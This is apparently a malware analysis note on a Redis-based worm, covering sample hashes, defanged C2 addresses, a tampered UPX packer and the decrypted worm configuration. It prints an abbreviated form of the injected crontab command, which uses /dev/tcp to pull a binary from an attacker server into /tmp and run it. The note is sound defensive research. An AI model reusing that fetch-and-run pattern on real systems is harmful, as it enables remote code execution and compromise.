# 78 - Redis: `/dev/tcp` cron fetching `GET /linux` (two C2) and an encrypted ELF

Static analysis only (2026-12-31). No sample was executed and no server was contacted.

Two crontab lines injected through Redis: `exec 6<>/dev/tcp/<ip>/<port> && echo -n 'GET /linux' ... /tmp/<random name> <long argument>`. Same technique as folder 67. The long argument is the worm's encrypted configuration, decrypted below. The `redis_linux` binary (x86-64 ELF, 265 KB, no section headers, entry point outside the segments: custom packer or encryption) is truncated and cannot be unpacked (see below).

## Samples

| File | Size | SHA-256 |
|---|---|---|
| `1e55c0868ba93ba0_redis_x.sh` | 1018 B | `1e55c0868ba93ba0bdd001cf619a74925dc741fafa6518caf205569570723b38` |
| `f72b98c94f59066a_redis_x.sh` | 1044 B | `f72b98c94f59066a129fae72a0e66b24def76bc019c1701eb7a6725cf5600a59` |
| `be37c20ed840ef6f_redis_linux` | 264984 B | `be37c20ed840ef6f5dd8b5369ab22ae3c3e09f57a06fd955eeab48161291bb41` |

## IOCs (defanged)

- C2: `47[.]242[.]65[.]76:8347`, `43[.]130[.]248[.]217:6892` (`GET /linux`)
- Cron marker: random 10-character file name in `/tmp`

## Limits

Binaries are not published. Attacker secrets are redacted.

## Packer and configuration (update 2026-12-31)

- **Packer:** the `redis_linux` binary is UPX with the `UPX!` magic replaced by `0000` (NRV2E 32-bit, main block 8,101,548 bytes unpacked). Stock unpackers refuse it. A hand-written decoder verified the first block (the original 456-byte ELF header).
- **Truncated:** the captured file is 265 KB of 3.7 MB of compressed data, so it cannot be unpacked. Its block sizes match the complete sample in folder 23 (`a505de0a...`): same build of the Rust worm described there. The folder 67 sample (`a900a73a...`) is truncated the same way.
- **Cron configuration:** decrypted with the `enc.rs` scheme from folder 23 (`data = cipher || key (L bytes) || 2 bytes`, `L = data[-2] ^ data[-1]`, `out[i] = in[i] ^ k[i%L] ^ k[L-1-i%L]`). Keys of 28 and 30 bytes. The plaintext is one letter (`A` / `M`) followed by 30 `IP:port` entries each; the two lists share 11 nodes. **43 unique nodes** in total, all different IPs (mostly Chinese cloud: Tencent, Alibaba, Baidu), no passwords.
- Nodes: 8[.]134[.]178[.]145:7968, 8[.]155[.]57[.]226:9107, 8[.]217[.]111[.]201:8176, 13[.]140[.]251[.]243:8265, 43[.]128[.]230[.]140:8458, 43[.]130[.]240[.]4:9700, 43[.]130[.]248[.]217:6892, 43[.]133[.]13[.]152:8310, 43[.]153[.]144[.]155:8022, 43[.]153[.]162[.]124:6990, 43[.]153[.]169[.]218:7687, 43[.]153[.]170[.]127:6057, 43[.]160[.]230[.]121:6379, 43[.]163[.]223[.]137:8774, 43[.]163[.]224[.]54:7768, 43[.]163[.]239[.]191:6105, 43[.]167[.]5[.]123:8823, 43[.]167[.]10[.]214:8461, 43[.]167[.]13[.]49:6348, 43[.]167[.]159[.]111:6574, 43[.]167[.]235[.]179:8607, 43[.]167[.]240[.]204:7050, 43[.]167[.]244[.]198:8418, 43[.]167[.]252[.]231:7956, 47[.]95[.]246[.]31:8982, 47[.]98[.]149[.]209:6392, 47[.]242[.]65[.]76:8347, 49[.]235[.]30[.]148:7826, 60[.]205[.]215[.]190:8124, 78[.]17[.]73[.]51:6203, 103[.]118[.]255[.]215:7850, 111[.]231[.]57[.]215:8294, 118[.]190[.]144[.]71:6880, 120[.]48[.]157[.]181:9562, 123[.]57[.]50[.]44:7061, 123[.]57[.]51[.]183:6707, 123[.]60[.]184[.]107:9030, 124[.]156[.]219[.]53:6550, 152[.]32[.]240[.]167:9556, 169[.]58[.]83[.]239:6934, 180[.]76[.]52[.]207:6334, 180[.]76[.]137[.]37:60135, 220[.]180[.]99[.]71:60105
- YARA rule `UPX_Packed_ELF_Tampered_Magic` (`new_samples_2026-12-31.yar`) also matches the `redis_linux` samples of folders 23 and 67.

## Update 2027-01-02

New sample: `ff09134bd7d38a52_redis_x.sh` (`ff09134bd7d38a52dec87517891fabc8edfe81988b3a83ce2a76aa07d8f49d9a`, 998 B).
